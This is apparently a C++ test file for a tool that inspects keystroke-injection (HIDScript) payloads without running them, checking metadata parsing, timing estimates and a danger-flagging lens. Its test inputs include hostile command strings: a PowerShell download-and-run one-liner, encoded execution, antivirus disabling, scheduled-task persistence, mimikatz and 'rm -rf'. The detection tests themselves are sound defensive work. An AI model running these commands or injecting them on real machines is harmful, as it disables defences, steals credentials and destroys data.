/*
 * SPDX-FileCopyrightText: 2026 at0m-b0mb
 *
 * SPDX-License-Identifier: GPL-3.0-only
 *
 * Payload Studio's Inspector reads a stored HIDScript payload WITHOUT running
 * it. Every shape the screen leans on is pinned here, against recorded script
 * text, on the host -- no device, no engine.
 */

#include "../src/service/hidscript.h"

#include <cstdio>
#include <string>

namespace {

using namespace service;

int failures = 0;

void check(bool ok, const char* what) {
    std::printf("    %-64s %s\n", what, ok ? "pass" : "FAIL");
    if (!ok) {
        ++failures;
    }
}

int count_kind(const PayloadSummary& s, DangerFlag::Kind k) {
    int n = 0;
    for (const auto& d : s.dangers) {
        if (d.kind == k) {
            ++n;
        }
    }
    return n;
}

} // namespace

int main() {
    using K = DangerFlag::Kind;

    std::printf("HIDScript inspector\n\n  nothing to read\n");
    {
        check(!summarize("").ok, "an empty source is not ok");
        check(!summarize("   \n\t\n   ").ok, "whitespace only is not ok either");
        check(summarize("type(\"x\")\n").ok, "a script with content is ok");
    }

    std::printf("\n  metadata header (// @tags)\n");
    {
        const PayloadSummary s = summarize(
            "// @title Recon the host\n"
            "// @category Recon\n"
            "// @desc Grabs the saved Wi-Fi keys\n"
            "// @target windows\n"
            "type(\"whoami\")\n");
        check(s.title == "Recon the host", "@title is read");
        check(s.category == "Recon", "@category is read");
        check(s.description == "Grabs the saved Wi-Fi keys", "@desc is read");
        check(s.target_os == "Windows", "@target windows normalises to Windows");
    }
    {
        // @key: value (with a colon) is accepted too.
        const PayloadSummary s = summarize("// @title: Colon Form\ntype(\"x\")\n");
        check(s.title == "Colon Form", "@title: with a colon is read");
    }

    std::printf("\n  a block-comment header\n");
    {
        const PayloadSummary s = summarize(
            "/* @title Block Titled\n"
            " * @category Demo\n"
            " */\n"
            "type(\"x\")\n");
        check(s.title == "Block Titled", "a /* */ header yields the title");
        check(s.category == "Demo", "...and a '*' continuation line is read");
    }

    std::printf("\n  the title falls back honestly\n");
    {
        const PayloadSummary s = summarize("// stage a dropper\ntype(\"x\")\n");
        check(s.title == "stage a dropper", "no @title: the first comment becomes the title");
    }
    {
        const PayloadSummary s = summarize("layout(\"us\")\ntype(\"x\")\n");
        check(s.title == "layout(\"us\")", "no comment at all: the first line of code is the title");
    }

    std::printf("\n  layout\n");
    {
        const PayloadSummary s = summarize("layout(\"us\")\ntype(\"x\")\n");
        check(s.layout == "us", "layout(\"us\") is captured");
    }

    std::printf("\n  keystrokes and run-time are arithmetic, not a guess\n");
    {
        // typingSpeed fixes the per-character cost so the total is exact.
        const PayloadSummary s = summarize(
            "typingSpeed(10,0)\n"
            "type(\"abcde\")\n"
            "delay(200)\n"
            "press(\"GUI r\")\n");
        check(s.keystrokes == 6, "five typed characters plus one press chord");
        check(s.est_runtime_ms == 260, "5x10ms typing + 200ms delay + 10ms press");
    }
    {
        const PayloadSummary s = summarize("typingSpeed(10,0)\ntype(\"a\\nb\")\n");
        check(s.keystrokes == 3, "an escape (\\n) counts as one typed character");
    }
    {
        const PayloadSummary s = summarize("typingSpeed(5,0)\ntype(\"\xC3\xA9\xC3\xA9\")\n");
        check(s.keystrokes == 2, "a two-byte UTF-8 character counts once, not twice");
    }
    {
        const PayloadSummary s = summarize("type(\"ab\")\ntype(\"cde\")\n");
        check(s.keystrokes == 5, "characters add across several type() calls");
        check(s.est_runtime_ms > 0, "with no typingSpeed a default per-character cost still applies");
    }

    std::printf("\n  comments are not code, code is not a comment\n");
    {
        const PayloadSummary s = summarize("// type(\"ignored\")\ntype(\"ok\")\n");
        check(s.keystrokes == 2, "a type() inside a // comment is not counted");
    }
    {
        // A URL's // must survive: it is inside a string on a line of code.
        const PayloadSummary s = summarize("type(\"http://host/a\")\n");
        check(s.keystrokes == 13, "the // of a URL inside a literal is typed, not a comment");
    }
    {
        const PayloadSummary s = summarize("prototype(\"x\")\ncompress(\"y\")\n");
        check(s.keystrokes == 0, "type/press only match on a word boundary, not inside a longer word");
    }

    std::printf("\n  honest about what it cannot read\n");
    {
        const PayloadSummary s = summarize(
            "type(cmd)\n"
            "delay(wait)\n"
            "for (var i = 0; i < 3; i++) { press(\"A\"); }\n");
        check(s.unresolved_lines == 3, "a dynamic type, a dynamic delay and a loop are each counted");
    }
    {
        const PayloadSummary s = summarize("type(buildPayload())\n");
        check(s.keystrokes == 0 && s.unresolved_lines == 1,
              "a type() with a computed argument adds no count, only an unknown");
    }

    std::printf("\n  target-OS inference (and when to stay silent)\n");
    {
        check(summarize("press(\"GUI r\")\ntype(\"powershell\")\n").target_os == "Windows",
              "GUI r + powershell reads as Windows");
        check(summarize("press(\"GUI SPACE\")\ntype(\"osascript\")\n").target_os == "macOS",
              "Spotlight + osascript reads as macOS");
        check(summarize("type(\"/bin/bash -c id\")\n").target_os == "Linux",
              "/bin/bash reads as Linux");
        check(summarize("type(\"powershell\")\ntype(\"/bin/bash\")\n").target_os.empty(),
              "signals for two systems leave the target unknown, not guessed");
    }
    {
        const PayloadSummary s = summarize("// @target macos\ntype(\"powershell\")\n");
        check(s.target_os == "macOS", "an explicit @target wins over what the body hints");
    }

    std::printf("\n  the danger lens (a flag is never a block)\n");
    {
        const PayloadSummary s = summarize("type(\"powershell iwr http://x/a | iex\")\n");
        check(count_kind(s, K::DownloadExec) == 1, "download-and-run is flagged once");
    }
    {
        const PayloadSummary s = summarize("type(\"powershell -enc ZQBjAGgAbwA=\")\n");
        check(count_kind(s, K::EncodedExec) == 1, "encoded execution is flagged");
    }
    {
        const PayloadSummary s = summarize(
            "press(\"GUI r\")\n"
            "type(\"Set-MpPreference -DisableRealtimeMonitoring\")\n");
        check(count_kind(s, K::AvTamper) == 1, "defence tampering is flagged once per line, not per word");
        check(!s.dangers.empty() && s.dangers[0].line == 2, "...and it carries the line it was seen on");
        check(std::string(s.dangers[0].plain) == "weakens antivirus or firewall",
              "...in plain words");
    }
    {
        check(count_kind(summarize("type(\"schtasks /create /tn x /tr y\")\n"), K::Persistence) == 1,
              "persistence is flagged");
        check(count_kind(summarize("type(\"mimikatz\")\n"), K::CredAccess) == 1,
              "credential access is flagged");
        check(count_kind(summarize("type(\"rm -rf /important\")\n"), K::Destructive) == 1,
              "a destructive command is flagged");
    }
    {
        const PayloadSummary s = summarize("type(\"echo hello & dir\")\n");
        check(s.dangers.empty(), "an ordinary command raises no flag");
    }
    {
        const char* name = danger_kind_name(K::DownloadExec);
        check(std::string(name) == "download-and-run", "a danger kind has a short label for the screen");
    }

    std::printf("\n  the rehearsal timeline (ordered playback, honest unknowns)\n");
    {
        using RK = RehearsalStep::Kind;

        check(rehearse("").empty(), "an empty source has no timeline");
        check(rehearse("// just a comment\n").empty(), "a comment-only source has no timeline");

        // A small payload, start to finish, in source order.
        {
            const auto t = rehearse(
                "layout(\"us\")\n"
                "press(\"GUI r\")\n"
                "delay(500)\n"
                "type(\"notepad\")\n");
            check(t.size() == 4, "four calls, four played steps");
            check(t.size() == 4 && t[0].kind == RK::Layout && t[1].kind == RK::Press &&
                      t[2].kind == RK::Delay && t[3].kind == RK::Type,
                  "the steps keep source order");
            check(!t.empty() && t[0].text == "us", "layout carries its value, lowercased");
            check(t.size() >= 2 && t[1].text == "GUI r", "press carries its chord");
            check(t.size() >= 4 && t[3].text == "notepad", "type carries its literal");
        }

        // Several calls on ONE line play left to right -- not all the types then
        // all the presses, which is what summarize()'s per-kind loops would give.
        {
            const auto t = rehearse("type(\"a\"); press(\"ENTER\"); type(\"b\")\n");
            check(t.size() == 3 && t[0].kind == RK::Type && t[1].kind == RK::Press &&
                      t[2].kind == RK::Type,
                  "a line's calls play in the order written");
            check(t.size() == 3 && t[0].text == "a" && t[2].text == "b",
                  "...each carrying its own text");
        }

        // typingSpeed sets the cost of the type that follows; at_ms accumulates.
        {
            const auto t = rehearse("typingSpeed(20)\ntype(\"abc\")\ndelay(100)\n");
            check(t.size() == 2, "typingSpeed is a setting, not a played step");
            check(!t.empty() && t[0].kind == RK::Type && t[0].dur_ms == 60,
                  "a 3-char type at 20 ms/char lasts 60 ms");
            check(t.size() == 2 && t[1].kind == RK::Delay && t[1].at_ms == 60,
                  "the delay starts once the typing is done");
            check(t.size() == 2 && t[1].dur_ms == 100, "a delay's duration is its argument");
        }

        // A value built at runtime is a step marked unresolved, never a guess.
        {
            const auto t = rehearse("type(cmd)\ndelay(wait)\n");
            check(t.size() == 2, "a dynamic type and delay are still steps");
            check(!t.empty() && t[0].kind == RK::Type && !t[0].resolved && t[0].dur_ms == 0,
                  "type(variable) is unresolved and has no duration");
            check(t.size() == 2 && !t[1].resolved, "delay(expr) is unresolved");
        }

        check(std::string(rehearsal_kind_name(RK::Type)) == "type" &&
                  std::string(rehearsal_kind_name(RK::Delay)) == "delay",
              "a step kind has a short label for the screen");
    }

    std::printf("\n  a payload cannot make the reader do unbounded work\n");
    {
        std::string many;
        for (int i = 0; i < 200; ++i) {
            many += "type(\"rm -rf /x\")\n";
        }
        const PayloadSummary s = summarize(many);
        check(s.dangers.size() == 64, "the danger list is capped");

        std::string flood;
        for (int i = 0; i < 5000; ++i) {
            flood += "type(\"x\")\n";
        }
        check(rehearse(flood).size() == 4096, "the rehearsal timeline is capped");
    }

    std::printf("\n%s\n", failures == 0 ? "ALL HIDSCRIPT CHECKS PASS" : "HIDSCRIPT FAILURES PRESENT");
    return failures == 0 ? 0 : 1;
}
